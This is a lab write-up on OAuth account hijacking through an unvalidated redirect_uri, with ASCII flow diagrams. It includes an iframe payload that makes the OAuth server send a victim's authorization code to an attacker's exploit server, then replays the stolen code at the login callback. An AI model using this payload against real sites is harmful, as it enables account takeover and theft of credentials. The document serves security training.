## Lab: OAuth account hijacking via redirect_uri
```
┌──────────────────────────────────────────────────────────────────────────────┐
│ 1. NORMAL OAUTH LOGIN FLOW                                                   │
└──────────────────────────────────────────────────────────────────────────────┘

 User                  Client Application                OAuth Server
   │                           │                              │
   │ 1. Click "Login"          │                              │
   ├──────────────────────────►│                              │
   │                           │                              │
   │                           │ 2. Redirect to               │
   │                           ├─────────────────────────────►│
   │                           │    /authorize                │
   │                           │                              │
   │                           │                              │
   │◄──────────────────────────┼──────────────────────────────┤
   │ 3. Login page             │                              │
   │                           │                              │
   │ 4. Enter credentials      │                              │
   ├─────────────────────────────────────────────────────────►│
   │                           │                              │
   │◄──────────────────────────┼──────────────────────────────┤
   │ 5. Redirect with code     │                              │
   │                           │                              │
   ├──────────────────────────►│                              │
   │                           │                              │
   │                           │ 6. Exchange code for token   │
   │                           ├─────────────────────────────►│
   │                           │                              │
   │                           │◄─────────────────────────────┤
   │                           │ 7. Access token              │
   │                           │                              │
   │◄──────────────────────────┤                              │
   │ 8. Logged in              │                              │
```

### Goal
Steal victim's auth code, after logging in

### Vulnerability
Target's website allows redirect to any given url. Consider that:
1. User logs out
2. User clicks log in, but is redirected to oath provider.
3. User is redirected back to website without entering credentials in `oauth` provider.
```
┌──────────────────────────────────────────────────────────────────────────────┐
│ 2. LOGOUT AND LOGIN AGAIN (SESSION STILL EXISTS)                             │
└──────────────────────────────────────────────────────────────────────────────┘

 User                  Client Application                OAuth Server
   │                           │                              │
   │ 1. Logout                 │                              │
   ├──────────────────────────►│                              │
   │                           │                              │
   │                           │ (Local session removed)      │
   │                           │                              │
   │ 2. Login again            │                              │
   ├──────────────────────────►│                              │
   │                           │                              │
   │                           │ 3. Redirect to OAuth (vulnerability is here)
   │                           ├─────────────────────────────►│
   │                           │                              │
   │                           │                              │
   │◄──────────────────────────┼──────────────────────────────┤
   │ 4. No credentials needed  │                              │
   │    (OAuth session active) │                              │
   │                           │                              │
   │◄──────────────────────────┼──────────────────────────────┤
   │ 5. Authorization code     │                              │
   │                           │                              │
   ├──────────────────────────►│                              │
   │                           │ Exchange code → token        │
   │                           ├─────────────────────────────►│
   │                           │                              │
   │◄──────────────────────────┤                              │
   │ 6. Logged in again        │                              │
```

**Attacker**: can give the victim a prepared snippet to tell the `oauth` server to redirect to attacker's website along with victim's auth access code

1. User clicks log in, but is redirected to `oauth` provider along with malicious redirect URL
   1. `oauth` provider forwards response to Attacker's website
2. Attacker steals the code
3. Attacker uses the stolen token to login

```
┌──────────────────────────────────────────────────────────────────────────────┐
│ 3. ACCOUNT HIJACKING VIA MALICIOUS REDIRECT_URI                              │
└──────────────────────────────────────────────────────────────────────────────┘

 Victim                Client App         OAuth Server         Attacker
    │                      │                    │                  │
    │ 1. Clicks            │                    │                  │
    │    malicious link    │                    │                  │
    ├─────────────────────►│                    │                  │
    │                      │ Redirect to OAuth  │                  │
    │                      ├───────────────────►│                  │
    │                      │                    │                  │
    │                      │◄───────────────────┤                  │
    │                      │ OAuth redirects to │                  │
    │                      │ attacker URI       │                  │
    │                      ├──────────────────────────────────────►│
    │                      │                    │                  │
    │                      │                    │                  │
    │                      │                    │      2. Steal    │
    │                      │                    │      auth code   │
    │                      │                    │                  │
    │                      │                    │◄─────────────────┤
    │                      │                    │                  │
    │                      │                    │                  │
    │                      │                    │      3. Exchange │
    │                      │                    │◄─────────────────┤
    │                      │                    │      code/token  │
    │                      │                    │                  │
    │                      │                    │                  │
    │                      │                    │                  │
    │                      │                    │      4. Login as │
    │                      │                    │      victim      │
```

This flaw allows user to login again without entering credentials.

### Attack
1. Prepare `4-exploit.html` to deliver to victim
```html
<iframe src="https://oauth-YOUR-LAB-OAUTH-SERVER-ID.oauth-server.net/auth?client_id=YOUR-LAB-CLIENT-ID&redirect_uri=https://YOUR-EXPLOIT-SERVER-ID.exploit-server.net&response_type=code&scope=openid%20profile%20email"></iframe>
```
2. Victim's visits the link which makes the redirect-url to send the `oauth` provider code to attacker's website. Prepare malicious link containing:
   - `oauth` provider URL
   - `client_id`
   - Malicious `redirect_url` 
   ![alt text](image-1.png)
3. Attacker can see forwarded code intended to the victim.
   ![alt text](image.png)
4. Attacker can complete login with
https://YOUR-LAB-ID.web-security-academy.net/oauth-callback?code=STOLEN-CODE
![alt text](image-2.png)